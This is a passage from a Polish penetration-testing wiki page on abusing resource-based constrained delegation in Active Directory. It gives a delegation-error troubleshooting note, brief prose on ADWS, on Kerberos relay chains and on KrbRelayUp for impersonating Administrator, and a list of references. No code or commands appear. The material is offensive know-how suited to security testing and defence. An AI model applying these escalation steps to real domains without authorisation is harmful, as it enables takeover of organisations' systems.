- **`KDC_ERR_BADOPTION`** podczas S4U2Proxy: sprawdź ograniczenia delegowania konta, którego tożsamość jest podszywana, flagę przekazywalności biletu dowodowego oraz to, czy klasyczne KCD lub deskryptor RBCD celu zezwala na ten etap. To **błąd zasad delegowania KDC**, a nie test sprawdzający, czy usługa docelowa działa ani czy użytkownik ma dostęp na poziomie aplikacji. Niezarejestrowany docelowy SPN zwykle powoduje natomiast błąd **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Uwagi, przekazywanie uwierzytelniania i alternatywy

- Jeśli LDAP jest filtrowany, możesz też zapisać deskryptor zabezpieczeń RBCD za pośrednictwem usług sieci Web Active Directory (ADWS). Zobacz:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Łańcuchy przekazywania Kerberos często kończą się na RBCD, aby jednym krokiem uzyskać uprawnienia SYSTEM na komputerze lokalnym. Zobacz praktyczne przykłady od początku do końca:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Jeśli podpisywanie LDAP/powiązanie kanału są **wyłączone** i możesz utworzyć konto komputera, narzędzia takie jak **KrbRelayUp** mogą przekazać wymuszone uwierzytelnienie Kerberos do LDAP i ustawić atrybut `msDS-AllowedToActOnBehalfOfOtherIdentity` dla konta komputera na obiekcie komputera docelowego, a następnie natychmiast podszyć się pod użytkownika **Administrator** za pośrednictwem S4U z komputera spoza środowiska.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Wagging the Dog: nadużycie delegowania ograniczonego opartego na zasobach w celu ataku na Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Kilka słów o delegowaniu – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Delegowanie ograniczone oparte na zasobach Kerberos: przejęcie obiektu komputera](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – nadużywanie delegowania ograniczonego opartego na zasobach](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberos zabił domenę: przegląd ofensywnego wykorzystania Kerberosa](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (oficjalne)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Krótka ściągawka dla Linuksa z aktualną składnią](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (wyłączone podpisywanie LDAP → przekazywanie Kerberosa do RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv — badanie RBCD między domenami i lasami](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv — badanie RBCD między domenami i lasami: część 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Gałąź Impacket projektu Synacktiv — cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn — omówienie delegowania ograniczonego Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications — S4U2Self między domenami](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft Open Specifications — SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn — wykrywanie i eliminowanie użycia RC4 w Kerberosie](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications — szczegóły S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw — wykorzystanie RBCD przy użyciu zwykłego konta użytkownika](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade — nadużywanie delegowania ograniczonego bez przejścia protokołu wobec kont bez SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security — nadużywanie delegowania ograniczonego bez przejścia protokołu wobec kont bez SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [PR #2324 w Impacket — S4U2Proxy z U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU — używanie ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn — włączanie rejestrowania zdarzeń Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
